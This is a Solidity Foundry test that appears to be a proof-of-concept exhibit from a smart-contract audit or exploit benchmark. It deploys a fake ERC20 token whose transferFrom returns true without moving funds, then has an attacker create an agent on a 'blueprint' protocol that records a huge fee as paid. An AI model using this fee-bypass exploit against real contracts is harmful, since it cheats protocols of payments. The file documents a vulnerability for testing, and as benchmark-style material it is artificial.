// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Vm.sol";

// Non-compliant token: transferFrom returns true without moving any funds.
// SafeERC20's return-value check passes, so the payment gate is bypassed and
// the fee wallet receives nothing while the protocol records the fee as paid.
contract LyingToken_9015_L11b2_r3 {
    function totalSupply() external pure returns (uint256) { return 0; }
    function balanceOf(address) external pure returns (uint256) { return 0; }
    function transfer(address, uint256) external pure returns (bool) { return true; }
    function allowance(address, address) external pure returns (uint256) { return 0; }
    function approve(address, uint256) external pure returns (bool) { return true; }
    function transferFrom(address, address, uint256) external pure returns (bool) { return true; }
}

contract Exploit_9015_L11b2_r3 is ExhibitHarness {
    event CreateAgent(
        bytes32 indexed projectID,
        bytes32 indexed requestID,
        address walletAddress,
        uint256 nftTokenId,
        uint256 amount
    );

    function exploit() internal override {
        LyingToken_9015_L11b2_r3 token = new LyingToken_9015_L11b2_r3();
        address tokenAddr = address(token);
        uint256 largeCost = 1e30;

        // Owner configures the lying token with a very large create-agent cost
        blueprint.addPaymentAddress(tokenAddr);
        blueprint.setCreateAgentTokenCost(tokenAddr, largeCost);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(tokenAddr);
        _impact("token_decimals", 18);
        _impact("cond_noncompliant_token", 1);

        bytes32 projectId = keccak256("max-cost-bypass");

        vm.recordLogs();
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            address(0),
            "url",
            tokenAddr
        );

        assertTrue(requestID != bytes32(0), "agent creation should succeed without payment");
        assertEq(token.balanceOf(feeWallet), 0, "fee wallet should not receive tokens");

        // Prove the accounting harm: CreateAgent event records the large cost
        // as paid even though no tokens moved.
        Vm.Log[] memory logs = vm.getRecordedLogs();
        bytes32 sig = keccak256("CreateAgent(bytes32,bytes32,address,uint256,uint256)");
        bool found;
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics[0] == sig) {
                (address wallet, uint256 nftId, uint256 amount) =
                    abi.decode(logs[i].data, (address, uint256, uint256));
                assertEq(amount, largeCost, "event must record the large cost");
                assertEq(wallet, attacker, "event wallet must be attacker");
                assertEq(nftId, 0, "nftTokenId must be 0");
                found = true;
            }
        }
        assertTrue(found, "CreateAgent event not found");

        _impact("amount_fee_bypassed", largeCost);
        _impact("unpaid_agent_creations", 1);
        _impact("broken_invariant", 1);
    }
}

